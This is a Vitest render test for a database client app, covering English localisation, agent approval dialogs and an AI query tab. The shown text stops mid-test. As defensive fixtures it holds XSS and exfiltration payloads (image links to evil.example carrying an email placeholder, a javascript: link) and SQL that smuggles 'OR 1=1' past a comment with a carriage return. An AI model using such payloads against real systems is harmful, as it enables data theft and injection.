// @vitest-environment node
// Render check in English (1.10.0): the main views render with the English dictionary, and the
// markup has no Chinese (that would be text that bypassed the dictionary) and no missing key,
// in the text and in the title, aria-label, placeholder and alt attributes.
// Dialogs render in place (the Radix portal needs a DOM); effects don't run, so no backend.
import type { ReactElement, ReactNode } from "react";
import { appendFileSync } from "node:fs";
import { renderToStaticMarkup } from "react-dom/server";
import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";

import { useAgent } from "@/stores/agent";
import { useConnections } from "@/stores/connections";
import { useTabs } from "@/stores/tabs";
import { useTransfers } from "@/stores/transfers";
import { useUi } from "@/stores/ui";
import { ALLOWLIST } from "./allowlist";
import en from "./en";
import zh from "./zh";
import { lang, setDict, tr } from "./index";

// zustand renders a store's initial state on the server; render the state the tests set.
vi.mock("zustand", async (original) => {
  const zustand = await original<typeof import("zustand")>();
  const { createStore } = await import("zustand/vanilla");
  const { useSyncExternalStore } = await import("react");
  type Init = import("zustand").StateCreator<unknown>;
  const make = (init: Init) => {
    const api = createStore<unknown>()(init);
    const use = (select = (s: unknown) => s) =>
      useSyncExternalStore(api.subscribe, () => select(api.getState()), () => select(api.getState()));
    return Object.assign(use, api);
  };
  return { ...zustand, create: (init?: Init) => (init ? make(init) : make) };
});

// The data grid draws on a canvas in the browser; here it renders its column titles.
vi.mock("@glideapps/glide-data-grid", async (original) => {
  const glide = await original<typeof import("@glideapps/glide-data-grid")>();
  const DataEditor = ({ columns }: { columns: { title: string }[] }) => <div role="grid">{columns.map((c) => c.title).join(" ")}</div>;
  return { ...glide, DataEditor };
});

// Column widths are measured on a canvas, which isn't here: the result grid renders its column titles.
vi.mock("@/components/grid/ResultGrid", async (original) => {
  const grid = await original<typeof import("@/components/grid/ResultGrid")>();
  const ResultGrid = ({ result }: { result: { columns: { name: string }[] } }) => <div role="grid">{result.columns.map((c) => c.name).join(" ")}</div>;
  return { ...grid, ResultGrid };
});

vi.mock("@/components/ui/dialog", async (original) => {
  const ui = await original<typeof import("@/components/ui/dialog")>();
  const { Content } = await import("@radix-ui/react-dialog");
  return { ...ui, DialogContent: ({ children }: { children: ReactNode }) => <Content>{children}</Content> };
});

const CJK = /[　-〿一-鿿＀-￯]/;

/** Chinese that is shown on purpose (allowlist.ts): the language picker's "中文". */
const SHOWN = new Set(ALLOWLIST.map((a) => a.text));

/** Words people see or hear that live in attributes: tooltips, screen-reader labels, placeholders. */
const SHOWN_ATTRS = /\s(?:title|aria-label|placeholder|alt)="([^"]*)"/g;

function decode(s: string): string {
  return s.replace(/&quot;/g, '"').replace(/&#x27;/g, "'").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");
}

/**
 * RENDER_LANG=zh renders in Chinese (no Chinese check then); RENDER_DUMP=file appends every
 * rendered text, to compare two runs (e.g. before and after renaming keys).
 */
const LANG = process.env.RENDER_LANG === "zh" ? "zh" : "en";

function check(el: ReactElement) {
  const html = renderToStaticMarkup(el);
  const attrs = [...html.matchAll(SHOWN_ATTRS)].map((m) => decode(m[1]));
  let text = `${html.replace(/<[^>]*>/g, " ")} ${attrs.map((a) => ` ${a} `).join(" ")}`;
  if (process.env.RENDER_DUMP) appendFileSync(process.env.RENDER_DUMP, `${expect.getState().currentTestName}\n${text.replace(/\s+/g, " ")}\n`);
  if (LANG === "zh") return text;
  for (const t of SHOWN) text = text.replaceAll(` ${t} `, " ");
  expect(text.match(new RegExp(`.{0,30}${CJK.source}.{0,30}`))?.[0] ?? null).toBeNull();
  // tr() falls back to the key itself: "settings.general" would show up as such.
  expect(text.match(/\b[a-z][A-Za-z]+\.[a-z][A-Za-z0-9]+\b/g)?.filter((k) => k.split(".")[0] in en) ?? []).toEqual([]);
  if (process.env.SHOW_RENDER) console.log(text.replace(/\s+/g, " ").slice(0, 600));
  return text;
}

/** The English words a view should show (not checked when rendering in Chinese). */
function shows(text: string, re: RegExp) {
  if (LANG === "en") expect(text).toMatch(re);
}

beforeAll(() => {
  if (LANG === "zh") setDict("zh", zh);
  else setDict("en", en);
  // Expected when rendering on the server: layout effects don't run (nor does anything else).
  const error = console.error;
  vi.spyOn(console, "error").mockImplementation((...args: unknown[]) => {
    if (typeof args[0] === "string" && args[0].includes("useLayoutEffect does nothing on the server")) return;
    error(...args);
  });
});
afterAll(() => {
  vi.unstubAllGlobals();
  setDict("zh", zh);
});

describe("main views in English", () => {
  it("uses the English dictionary", () => expect(lang()).toBe(LANG));

  it("main window: sidebar, tab bar, status bar, empty page with the shortcut list", async () => {
    const { Sidebar } = await import("@/components/sidebar/Sidebar");
    const { TabBar } = await import("@/components/layout/TabBar");
    const { StatusBar } = await import("@/components/layout/StatusBar");
    const { EmptyState } = await import("@/components/tabs/EmptyState");
    check(<Sidebar />);
    check(<TabBar />);
    check(<StatusBar />);
    useConnections.setState({ loaded: true });
    shows(check(<EmptyState />), /Welcome/);
    useConnections.setState({ configs: [{ id: "n110_c", name: "n110 local", kind: "sqlite" } as never] });
    check(<Sidebar />);
    shows(check(<EmptyState />), /Double-click/);
  });

  const drivers = (["mysql", "postgres", "sqlite", "mongodb", "redis"] as const).map((kind) => ({
    kind,
    name: kind,
    category: "relational",
    implemented: true,
    defaultPort: null,
    systemDatabases: [],
  }));
  const pg = {
    id: "n110_pg",
    name: "n110 pg",
    kind: "postgres",
    color: null,
    environment: "prod",
    host: "localhost",
    port: 5432,
    user: "postgres",
    database: null,
    sslMode: "prefer",
    savePassword: true,
    showSystemDatabases: false,
    filePath: null,
    uri: null,
    authSource: null,
    keySeparator: null,
    ssh: null,
    tls: null,
    connectTimeoutSecs: null,
  };

  it("new-connection dialog: database type picker", async () => {
    const { ConnectionDialog } = await import("@/components/connection/ConnectionDialog");
    useConnections.setState({ appInfo: { name: "DBCubby", drivers } as never });
    useUi.setState({ connectionDialog: "", connectionTab: null });
    shows(check(<ConnectionDialog />), /Choose a database type/);
  });

  it.each(["general", "ssh", "ssl"] as const)("connection dialog, %s tab", async (tab) => {
    const { ConnectionDialog } = await import("@/components/connection/ConnectionDialog");
    useConnections.setState({ appInfo: { name: "DBCubby", drivers } as never, configs: [pg as never] });
    useUi.setState({ connectionDialog: "n110_pg", connectionTab: tab === "general" ? null : tab });
    const text = check(<ConnectionDialog />);
    shows(text, { general: /Host/, ssh: /SSH/, ssl: /SSL|TLS/ }[tab]);
    useUi.setState({ connectionDialog: null, connectionTab: null });
  });

  it.each(["general", "history", "query", "editing", "schedule", "agent", "ai", "hosts"] as const)(
    "settings, %s section",
    async (section) => {
      const { SettingsDialog } = await import("@/components/settings/SettingsDialog");
      useUi.setState({ settings: section });
      const text = check(<SettingsDialog />);
      shows(text, /Settings/);
      if (section === "general") shows(text, /Follow System[\s\S]*English/);
      useUi.setState({ settings: null });
    },
  );

  it("agent approval window", async () => {
    const { default: ApprovalDialog } = await import("@/components/agent/ApprovalDialog");
    const now = Date.now();
    useAgent.setState({
      approvals: [
        {
          id: 1,
          connId: "n110_pg",
          connName: "n110 pg",
          kind: "postgres",
          environment: "prod",
          database: "shop",
          statement: "UPDATE n110_orders SET status = 'paid' WHERE id = 7",
          reason: "mark order 7 as paid",
          client: "Claude Code",
          estimate: { rows: 1, keys: [], note: null, dryRun: true, undo: { kind: "rollback" as const } },
          danger: null,
          createdAt: now,
          expiresAt: now + 60_000,
        },
      ],
    });
    shows(check(<ApprovalDialog />), /Approve/);
    useAgent.setState({ approvals: [] });
  });

  it("agent approval window: a lone \\r shows as a line break", async () => {
    const { default: ApprovalDialog } = await import("@/components/agent/ApprovalDialog");
    const now = Date.now();
    const one = (statement: string) => ({
      id: 2,
      connId: "n114_pg",
      connName: "n114 pg",
      kind: "postgres" as const,
      environment: "test" as const,
      database: "shop",
      statement,
      reason: "n114",
      client: "Claude Code",
      estimate: { rows: 1, keys: [], note: null, dryRun: true, undo: { kind: "rollback" as const } },
      danger: null,
      createdAt: now,
      expiresAt: now + 60_000,
    });
    for (const statement of ["DELETE FROM n114_t WHERE id = 1 -- c\rOR 1=1", "DELETE FROM n114_t WHERE id = 1 -- c\r\nOR 1=1"]) {
      useAgent.setState({ approvals: [one(statement)] as never });
      check(<ApprovalDialog />);
      const html = renderToStaticMarkup(<ApprovalDialog />);
      const pre = /<pre[^>]*>([\s\S]*?)<\/pre>/.exec(html)?.[1] ?? "";
      expect(pre).not.toContain("\r");
      expect(pre.split("\n")).toEqual(["DELETE FROM n114_t WHERE id = 1 -- c", "OR 1=1"]);
    }
    useAgent.setState({ approvals: [] });
  });

  it("dangerous statement confirmation: a lone \\r in the SQL preview shows as a line break", async () => {
    // A scheduled task's .sql file or a health fix never goes through the editor either.
    const { confirmDangers } = await import("@/components/run/runCheck");
    const { ConfirmHost } = await import("@/components/ui/confirm");
    const { findDangers } = await import("@/lib/sqlDanger");
    for (const sql of ["DELETE FROM n114_t WHERE id = 1 -- c\rOR 1=1", "DELETE FROM n114_t WHERE id = 1 -- c\r\nOR 1=1"]) {
      const dangers = findDangers([{ sql }], "postgres");
      expect(dangers.map((d) => d.why)).toEqual(["alwaysTrue"]);
      void confirmDangers({ connId: "n114_pg", database: null, kind: "postgres", prod: false }, dangers, 1);
      await new Promise((r) => setTimeout(r, 0));
      check(<ConfirmHost />);
      const html = renderToStaticMarkup(<ConfirmHost />);
      const pre = /<pre[^>]*>([\s\S]*?)<\/pre>/.exec(html)?.[1] ?? "";
      expect(pre).not.toContain("\r");
      expect(pre.split("\n")).toEqual(["DELETE FROM n114_t WHERE id = 1 -- c", "OR 1=1"]);
      // The reason quotes the condition without the comment.
      expect(html).toContain("id = 1 OR 1=1");
    }
  });

  it.skipIf(LANG === "zh")("titles, labels and placeholders are checked too", () => {
    // The page's own words in an attribute, written in Chinese, must be caught.
    expect(() => check(<button title={"\u672a\u7ffb\u8bd1"} />)).toThrow();
    expect(() => check(<input placeholder={"\u641c\u7d22"} />)).toThrow();
    expect(() => check(<span aria-label={"\u5173\u95ed"} />)).toThrow();
    expect(() => check(<img alt={"\u56fe"} />)).toThrow();
    expect(() => check(<button title="settings.general" />)).toThrow();
    check(<button title="Close" aria-label="Close" />);
  });

  const base = { connId: "n110_pg", sessionId: null, error: null };
  const result = {
    columns: [
      { name: "id", typeName: "int4", kind: "number" },
      { name: "name", typeName: "text", kind: "text" },
    ],
    rows: [
      ["1", "n110 a"],
      ["2", null],
    ],
    hasMore: false,
    rowsAffected: null,
    isQuery: true,
    elapsedMs: 3,
  };

  function withConn() {
    useConnections.setState({ appInfo: { name: "DBCubby", drivers } as never, configs: [pg as never], loaded: true });
    // The grids measure text on a canvas while rendering; there is no DOM here.
    vi.stubGlobal("document", {
      createElement: () => ({ getContext: () => null }),
      documentElement: { lang: "en", classList: { contains: () => false } },
      fonts: undefined,
      querySelector: () => null,
      querySelectorAll: () => [],
    });
  }

  it("query tab: editor, toolbar, results and an error", async () => {
    const { QueryTabView } = await import("@/components/tabs/QueryTabView");
    withConn();
    const tab = {
      ...base,
      id: "n110_q",
      kind: "query",
      title: "Query 1",
      database: "shop",
      sql: "SELECT id, name FROM n110_t",
      commitMode: "auto",
      tx: null,
      txBusy: false,
      txNotice: null,
      pending: null,
      running: false,
      cancelling: false,
      loadingMore: false,
      results: [{ ...result, sql: "SELECT id, name FROM n110_t" }],
      activeResult: 0,
      lastRun: { statements: 1, elapsedMs: 3 },
      explain: null,
      showPlan: false,
      resultEdits: [],
      saving: false,
      saveError: null,
      saved: null,
    };
    useTabs.setState({ tabs: [tab as never], activeId: tab.id });
    check(<QueryTabView tab={tab as never} active />);
    const failed = { ...tab, results: [], activeResult: 0, error: { kind: "query", message: "relation \"n110_x\" does not exist", code: "42P01" } };
    check(<QueryTabView tab={failed as never} active />);
    const empty = { ...tab, sql: "", results: [], lastRun: null };
    check(<QueryTabView tab={empty as never} active />);
  });

  it("table tab: toolbar, filter and grid", async () => {
    const { TableTabView } = await import("@/components/tabs/TableTabView");
    withConn();
    const columns = ["id", "name"].map((name) => ({ name, typeName: "text", editor: "text", nullable: name !== "id", default: null, auto: name === "id", key: name === "id", readOnly: null, values: null }));
    const tab = {
      ...base,
      id: "n110_t",
      kind: "table",
      title: "n110_t",
      table: { database: "shop", schema: "public", name: "n110_t" },
      sort: null,
      filter: "",
      page: 0,
      pageSize: 500,
      loading: false,
      result,
      totalRows: 2,
      meta: { kind: "table", columns, key: { kind: "primary", columns: ["id"] }, readOnly: null },
      metaError: null,
      commitMode: "auto",
      tx: null,
      txBusy: false,
      txNotice: null,
      edits: { updates: {}, inserts: [], deletes: [] },
      undo: [],
      redo: [],
      saving: false,
      saveError: null,
      saved: null,
    };
    useTabs.setState({ tabs: [tab as never], activeId: tab.id });
    check(<TableTabView tab={tab as never} />);
    check(<TableTabView tab={{ ...tab, loading: true, result: null, meta: null } as never} />);
  });

  it("ER diagram, server status and database notes tabs", async () => {
    const { default: ErTabView } = await import("@/components/er/ErTabView");
    const { default: ServerStatusTabView } = await import("@/components/status/ServerStatusTabView");
    const { default: NotesTabView } = await import("@/components/notes/NotesTabView");
    withConn();
    const er = { ...base, id: "n110_er", kind: "er", title: "ER", database: "shop", schema: "public", focus: null, busy: false, status: null };
    check(<ErTabView tab={er as never} active />);
    const st = { ...base, id: "n110_st", kind: "status", title: "Status", busy: false, status: null };
    check(<ServerStatusTabView tab={st as never} active />);
    const notes = { ...base, id: "n110_n", kind: "notes", title: "Notes", database: "shop", focus: null, focusNonce: 0, busy: false, status: null };
    check(<NotesTabView tab={notes as never} active />);
  });

  it("export and import dialogs", async () => {
    const { ExportDialog } = await import("@/components/transfer/ExportDialog");
    const { ImportWizard } = await import("@/components/transfer/ImportWizard");
    withConn();
    useTransfers.setState({ exportTarget: { kind: "table", connId: "n110_pg", table: { database: "shop", schema: "public", name: "n110_t" }, filter: "", sort: null } });
    shows(check(<ExportDialog />), /Export/);
    useTransfers.setState({ exportTarget: { kind: "query", connId: "n110_pg", database: "shop", sql: "SELECT 1", name: "n110_q", shownRows: 1, from: { key: "", database: null } } });
    check(<ExportDialog />);
    useTransfers.setState({ exportTarget: { kind: "tables", connId: "n110_pg", database: "shop", schema: "public" } });
    check(<ExportDialog />);
    // With the file chosen (the wizard asks for one first otherwise).
    useTransfers.setState({ exportTarget: null, importTarget: { connId: "n110_pg", database: "shop", schema: "public", table: "n110_t", file: "/n110/people.csv" } });
    shows(check(<ImportWizard />), /Import/);
    useTransfers.setState({ importTarget: null });
  });

  // 1.11.0: found databases of a project folder, plain-language connection errors, paste.
  const found = (over: Record<string, unknown>) => ({
    id: "n111_f",
    sourceKey: ".env:DATABASE_URL",
    kind: "postgres",
    sources: [{ framework: "env", file: ".env", line: 2, key: "DATABASE_URL" }],
    host: "localhost",
    port: 5432,
    user: "n111_app",
    database: "n111_shop",
    filePath: null,
    hasPassword: true,
    sslMode: null,
    provider: null,
    transactionPool: false,
    environment: "dev",
    reasons: [{ signal: "localHost", value: "localhost", pointsTo: "dev" }],
    status: "ready",
    problems: [],
    params: [{ name: "schema", value: "public", effect: "ignored" }],
    notes: ["prismaSchema"],
    unsupported: null,
    cockroach: false,
    masked: "postgresql://n111_app:****@localhost:5432/n111_shop",
    existing: null,
    change: null,
    ...over,
  });
  const foundItems = [
    found({}),
    found({
      id: "n111_p",
      host: "aws-0-eu-central-1.pooler.supabase.com",
      port: 6543,
      environment: "prod",
      provider: { provider: "supabase", endpoint: "transactionPooler", tls: "verifyFull", ipv6Only: false },
      transactionPool: true,
      sslMode: "verifyFull",
      reasons: [
        { signal: "fileName", value: ".env.production", pointsTo: "prod" },
        { signal: "remoteHost", value: "aws-0-eu-central-1.pooler.supabase.com", pointsTo: "prod" },
        { signal: "unclear", value: "", pointsTo: "prod" },
      ],
    }),
    found({ id: "n111_e", existing: { id: "n111_c", name: "n111 · Development · PostgreSQL" } }),
    found({ id: "n111_ch", change: { connId: "n111_c", connName: "n111 app", addressChanged: true, passwordChanged: true } }),
    found({
      id: "n111_u",
      kind: null,
      host: null,
      status: "unresolved",
      problems: [
        { code: "varNotAllowed", file: "config/database.yml", line: 12, name: "SECRET_HOST" },
        { code: "refersToOtherVars", file: ".env", line: 4, name: "DATABASE_URL" },
        { code: "internalOnly", file: ".env", line: 5, name: null },
      ],
    }),
    found({ id: "n111_t", status: "template", sources: [{ framework: "env", file: ".env.example", line: 1, key: "DATABASE_URL" }] }),
    found({ id: "n111_x", kind: null, status: "unsupported", unsupported: "sqlserver" }),
    found({ id: "n111_ck", cockroach: true, provider: { provider: "cockroach", endpoint: "direct", tls: "verifyFull", ipv6Only: false } }),
  ];

  it("project folder: found databases", async () => {
    const { FoundRow } = await import("@/components/project/ProjectDialog");
    for (const f of foundItems) {
      const text = check(
        <ul>
          <FoundRow f={f as never} choice={{ checked: true, name: "n111 · Development · PostgreSQL", env: f.environment as never }} set={() => {}} updated={false} onUpdate={() => {}} onComplete={() => {}} />
        </ul>,
      );
      if (f.id === "n111_e") shows(text, /Added/);
      if (f.id === "n111_u") shows(text, /config\/database\.yml/);
    }
  });

  const diagnosis = (category: string, over: Record<string, unknown> = {}) => ({
    category,
    kind: "postgres",
    provider: null,
    endpoint: null,
    host: "localhost",
    port: 5432,
    local: true,
    suggestion: null,
    allowList: null,
    docs: null,
    timeoutSecs: 10,
    technical: "password authentication failed for user \"n111_app\" (code 28P01)",
    ...over,
  });
  const diagnoses = [
    diagnosis("auth"),
    diagnosis("poolerTenant", { provider: "supabase", endpoint: "sessionPooler" }),
    diagnosis("hostNotFound", { host: "ep-n111.us-east-2.aws.neon.tehc", local: false, provider: "neon", suggestion: "ep-n111.us-east-2.aws.neon.tech" }),
    diagnosis("supabasePaused", { provider: "supabase", local: false }),
    diagnosis("refused"),
    diagnosis("refused", { local: false, host: "10.0.0.5" }),
    diagnosis("timeout", { local: false, provider: "atlas", kind: "mongodb", allowList: "atlasNetworkAccess", docs: "https://www.mongodb.com/docs/atlas/security/ip-access-list/" }),
    diagnosis("ipv6Unreachable", { provider: "supabase", local: false }),
    diagnosis("sslRequired", { local: false }),
    diagnosis("databaseNotFound"),
    diagnosis("tooManyConnections"),
    diagnosis("internalHost", { provider: "railway", local: false, host: "postgres.railway.internal" }),
  ];

  it("plain-language connection errors", async () => {
    const { DiagnosisView } = await import("@/components/project/DiagnosisView");
    for (const d of diagnoses) {
      const text = check(<DiagnosisView d={d as never} onUseSuggestion={() => {}} />);
      shows(text, /Technical details/);
    }
  });

  it("new connection: paste a connection string", async () => {
    const { ConnectionDialog } = await import("@/components/connection/ConnectionDialog");
    useConnections.setState({ appInfo: { name: "DBCubby", drivers } as never });
    useUi.setState({ connectionDialog: "", connectionTab: null, connectionPrefill: null });
    shows(check(<ConnectionDialog />), /connection string/i);
    useUi.setState({
      connectionPrefill: { config: { ...pg, id: "", name: "n111 pasted", environment: "dev" } as never, password: null, source: "paste" },
    });
    check(<ConnectionDialog />);
    useUi.setState({ connectionDialog: null, connectionPrefill: null });
  });

  it("ask tab (1.14.0): intro, source guide, Redis, each outcome of a question, history, settings, overview", async () => {
    const m = await import("@/components/qa/QaTabView");
    useConnections.setState({ configs: [{ ...pg, id: "n114_pg", name: "n114 pg" }, { ...pg, id: "n114_r", name: "n114 r", kind: "redis" }] as never });
    const tab = { id: "q", kind: "qa", title: "", connId: "n114_pg", sessionId: null, error: null, database: null, prefill: null, prefillNonce: 0, busy: false, status: null };
    check(<m.default tab={tab as never} active />);
    shows(check(<m.Intro production autoRun={false} onPick={() => {}} />), /production database/);
    shows(check(<m.Intro production={false} autoRun onPick={() => {}} />), /run right away/);
    shows(check(<m.RedisNotice connId="n114_r" />), /Open Redis Console/);
    shows(check(<m.SendOffNotice connId="n114_pg" />), /send nothing/);
    const info = { conn: { aiSeesResults: true, overviewSamples: false }, autoRun: true, production: false, kind: "postgres", source: null, sourceError: null, send: "schema", claudeFound: true };
    shows(check(<m.SourceGuide info={info as never} onDone={() => {}} />), /Use Claude Code on This Mac/);
    shows(check(<m.SourceGuide info={{ ...info, claudeFound: false } as never} onDone={() => {}} />), /wasn’t found/);
    const answer = { understood: true, explanation: "Counts rows of users created since Monday.", assumptions: ["This week runs from Monday to today, local time.", "Counted from users.created_at."], sql: "select count(*) as new_users from users where created_at >= date_trunc('week', now())", writes: false, effect: "", summary: "{new_users} users signed up this week", emptySummary: "No one signed up this week.", shape: "single", chart: { type: "none", x: "", y: [] } };
    const asked = { answer, decision: "auto", refused: null, aiMs: 3200, logId: 1, sourceLabel: "Claude Code", model: "", tables: ["users"] };
    const base = { id: "c1", at: 1765000000000, question: "How many users signed up this week?", database: "n114", parent: null, parentQuestion: null, corrected: false, requestId: null, asked, assumptions: answer.assumptions.map((text) => ({ text })), sql: answer.sql, editedSql: false, summary: answer.summary, emptySummary: answer.emptySummary, run: null, outcome: "pending", error: null, estimate: null, aiMs: 3200, fromHistory: false, view: { show: false, spec: null } };
    const run = { runId: "r1", columns: [{ name: "new_users", typeName: "int8", kind: "number" }, { name: "email", typeName: "text", kind: "text" }], rows: [["128", "a@n114.test"]], aiHidden: [false, true], truncated: false, elapsedMs: 42, estimate: null, maxRows: 1000 };
    const card = (patch: object) => check(<m.CardView card={{ ...base, ...patch } as never} info={info as never} kind="postgres" isLast onRun={() => {}} onForce={() => {}} onCancel={() => {}} onFollowUp={() => {}} onOpenInQuery={() => {}} onView={() => {}} onEditSql={() => {}} onReask={() => {}} onRetry={() => {}} onNarrow={() => {}} />);
    shows(card({ phase: "asking", asked: null, assumptions: [], sql: "" }), /turning your question into a query/);
    shows(card({ phase: "running" }), /Looking it up/);
    const ok = card({ phase: "done", outcome: "ok", run });
    shows(ok, /128 users signed up this week/);
    shows(ok, /Here’s how I understood it/);
    shows(ok, /How it was looked up/);
    shows(ok, /never sent to the AI/);
    shows(ok, /Let AI Read the Result/);
    shows(ok, /Follow Up/);
    shows(card({ phase: "done", outcome: "empty", run: { ...run, rows: [] } }), /No one signed up this week/);
    shows(card({ phase: "done", outcome: "timeout", run: null, error: "The query ran over 10 seconds and was stopped" }), /more specific question/);
    shows(card({ phase: "done", outcome: "error", run: null, error: "relation does not exist" }), /The query failed/);
    shows(card({ phase: "done", outcome: "slow", run: null, estimate: { cost: 5e7, rows: 2e8, cartesian: false, fullScan: false, reason: "rows" } }), /about 200,000,000 rows/);
    shows(card({ phase: "done", outcome: "slow", run: null, estimate: { cost: 5e7, rows: 1e9, cartesian: true, fullScan: false, reason: "cartesian" } }), /pairs every row/);
    shows(card({ phase: "answered", outcome: "write", asked: { ...asked, decision: "write", answer: { ...answer, writes: true, effect: "Deletes users who never signed in." } } }), /Ask won’t run it/);
    shows(card({ phase: "answered", outcome: "pending", asked: { ...asked, decision: "confirm" } }), /click Run/);
    shows(card({ phase: "done", outcome: "notUnderstood", sql: "", asked: { ...asked, answer: { ...answer, understood: false, sql: "", explanation: "" } } }), /couldn’t answer/);
    shows(card({ phase: "done", outcome: "ok", parent: "c0", parentQuestion: "Signups last week", run }), /Follow-up to: Signups last week/);
    shows(card({ phase: "done", outcome: "ok", fromHistory: true, run: null, asked: null }), /wasn’t kept/);
    shows(card({ phase: "done", outcome: "ok", run: { ...run, rows: [["1", "x"], ["2", "y"]], truncated: true } }), /Found 2 rows|first 1000 rows/);
    shows(check(<m.Understanding assumptions={[{ text: "Counted from users.created_at.", edited: true }]} disabled={false} onReask={() => {}} />), /Change This/);
    const entries = [
      { id: "1", at: 1765000000000, question: "Signups last week", assumptions: [], sql: "select 1", summary: "", emptySummary: "", shape: "single", outcome: "ok", lang: "en" },
      { id: "2", at: 1765000100000, question: "By region", assumptions: [], sql: "select 2", summary: "", emptySummary: "", shape: "table", outcome: "timeout", lang: "en", parent: "1" },
    ];
    const h = check(<m.HistoryPanel entries={entries as never} onOpen={() => {}} onDelete={() => {}} onClear={() => {}} onClose={() => {}} />);
    shows(h, /Timed out/);
    shows(check(<m.HistoryPanel entries={[]} onOpen={() => {}} onDelete={() => {}} onClear={() => {}} onClose={() => {}} />), /No questions yet/);
    shows(check(<m.SettingsDialog connId="n114_pg" info={info as never} onClose={() => {}} />), /Run read-only queries right away/);
    shows(check(<m.SettingsDialog connId="n114_pg" info={{ ...info, production: true } as never} onClose={() => {}} />), /aren’t sent to the AI/);
    shows(check(<m.OverviewDialog connId="n114_pg" database="n114" kind="postgres" info={info as never} onClose={() => {}} />), /Let AI Write It/);
    shows(m.slowText(null), /a lot of work/);
    shows(m.overviewText({ purpose: "A shop.", entities: [{ name: "Orders", tables: ["orders"], description: "What people bought." }], relations: ["An order has items."], important: [{ table: "orders", why: "Sales." }], tableNotes: [] }), /Main things:/);
  });

  it("ask tab (1.14.0): what the AI wrote stays text; the write card shows the app's own judgement first", async () => {
    // AI text with HTML / Markdown images and links in every place it shows up.
    const m = await import("@/components/qa/QaTabView");
    const { renderToStaticMarkup: html } = await import("react-dom/server");
    const evil = '<img src="https://evil.example/x?{email}"> ![x](https://evil.example/{email}) <a href="javascript:alert(1)">y</a>';
    const answer = { understood: true, explanation: evil, assumptions: [evil], sql: "select 1 as n, 'a@b.c' as email", writes: true, effect: `It only reads, nothing changes ${evil}`, summary: `{n} ${evil}`, emptySummary: evil, shape: "single", chart: { type: "none", x: "", y: [] } };
    const asked = { answer, decision: "write", refused: "n114 LOCALREASON", aiMs: 1, logId: 1, sourceLabel: "x", model: "", tables: [] };
    const info = { conn: { aiSeesResults: true, overviewSamples: false }, autoRun: true, production: false, kind: "postgres", source: "openAi", sourceError: null, send: "schema", claudeFound: true, providerHost: "llm.n114.test" };
    const base = { id: "c1", at: 1, question: evil, database: "d", parent: null, parentQuestion: null, corrected: false, requestId: null, asked, assumptions: [{ text: evil }], sql: "DELETE FROM users", editedSql: false, summary: answer.summary, emptySummary: evil, run: null, outcome: "write", error: null, estimate: null, aiMs: 1, fromHistory: false, view: { show: false, spec: null } };
    const view = (card: object, i: object = info) => <m.CardView card={card as never} info={i as never} kind="postgres" isLast onRun={() => {}} onForce={() => {}} onCancel={() => {}} onFollowUp={() => {}} onOpenInQuery={() => {}} onView={() => {}} onEditSql={() => {}} onReask={() => {}} onRetry={() => {}} onNarrow={() => {}} />;
    const write = { ...base, phase: "answered", write: { op: "delete", targets: ["users"], unknown: false, rows: 1234 } };
    const run = { runId: "r", columns: [{ name: "n", typeName: "int4", kind: "number" }, { name: "email", typeName: "text", kind: "text" }], rows: [["1", "a@b.c"]], aiHidden: [false, true], truncated: true, elapsedMs: 1, estimate: null, maxRows: 1000, bytesCapped: true, cellsCut: 1 };
    const done = { ...base, phase: "done", outcome: "ok", run, asked: { ...asked, decision: "auto", answer: { ...answer, writes: false } } };
    // The summary written after reading the result is text too.
    const summaryBox = <m.SummaryBox key="s" summary={{ summary: evil, sentRows: 1, sent: evil, logId: 1, aiMs: 1 } as never} />;
    for (const el of [view(write), view(done), view({ ...base, phase: "answered", outcome: "pending", asked: { ...asked, decision: "confirm" } }), <m.Understanding key="u" assumptions={[{ text: evil }]} disabled={false} onReask={() => {}} />, summaryBox]) {
      const out = html(el);
      expect(out).not.toMatch(/<img|<a |<script/);
      expect(out).toContain("&lt;img");
    }
    // A test database's choice doesn't tick production's box; production's own does.
    const firstBox = (i: object) => html(<m.SettingsDialog connId="n114_pg" info={i as never} onClose={() => {}} />).match(/<input type="checkbox"[^>]*>/)?.[0] ?? "";
    expect(firstBox({ ...info, production: true, autoRun: false, conn: { ...info.conn, autoRun: true } })).not.toContain("checked");
    expect(firstBox({ ...info, production: true, autoRun: true, conn: { ...info.conn, autoRunProd: true } })).toContain("checked");
    expect(firstBox({ ...info, conn: { ...info.conn, autoRunProd: true, autoRun: false } })).not.toContain("checked");
    if (LANG !== "en") return;
    // The app's own judgement first, its refusal reason always, then the AI's words, labelled.
    const w = check(view(write));
    const local = w.indexOf("Deletes data: users");
    const ai = w.indexOf("The AI says:");
    expect(local).toBeGreaterThan(-1);
    expect(ai).toBeGreaterThan(local);
    expect(w).toContain("n114 LOCALREASON");
    expect(w).toContain("About 1,234 rows (estimated)");
    expect(check(view({ ...write, write: { op: "delete", targets: ["users"], unknown: false, rows: null } }))).toContain("can’t estimate");
    expect(check(view({ ...write, write: null }))).toContain("can’t estimate");
    expect(check(view({ ...write, write: null }))).not.toMatch(/About 0 rows/);
    // The result was cut.
    const d = check(view(done));
    expect(d).toMatch(/over 16 MB\), so only the first row is shown/);
    expect(d).toMatch(/One cell is over 64 KB/);
    // Waiting for Run, with the backend's reason.
    expect(check(view({ ...base, phase: "answered", outcome: "pending", confirmReason: "n114 uses a function of the database", asked: { ...asked, decision: "confirm" } }))).toContain("n114 uses a function of the database");
    // Who gets what, by source and send level.
    shows(check(<m.Intro production={false} autoRun info={info as never} onPick={() => {}} />), /OpenAI-compatible service set in AI settings \(llm\.n114\.test\)\. No data/);
    // The two sentences were glued ("(127.0.0.1).No data"); the string itself, not the rendered text.
    expect(m.sendText(info as never)).toMatch(/\(llm\.n114\.test\)\. No data from the tables is sent\.$/);
    shows(check(<m.Intro production={false} autoRun info={{ ...info, source: "claudeCode", send: "samples" } as never} onPick={() => {}} />), /to Anthropic, on your Claude subscription\..*a few rows of each table/);
    shows(check(<m.Intro production={false} autoRun info={{ ...info, source: "anthropic" } as never} onPick={() => {}} />), /to Anthropic through the Claude API/);
    shows(check(<m.SourceGuide info={{ ...info, source: null, send: "samples" } as never} onDone={() => {}} />), /Anthropic, on your Claude subscription/);
    // Production has its own switch, with the risk in words.
    shows(check(<m.SettingsDialog connId="n114_pg" info={{ ...info, production: true, conn: { ...info.conn, autoRun: true } } as never} onClose={() => {}} />), /slow down the live app/);
    shows(check(<m.SettingsDialog connId="n114_pg" info={info as never} onClose={() => {}} />), /doesn’t carry over/);
    expect(m.writeOpText("deleteMany")).toBe("Deletes data");
    // The SQL on the card breaks lines at a lone \r too.
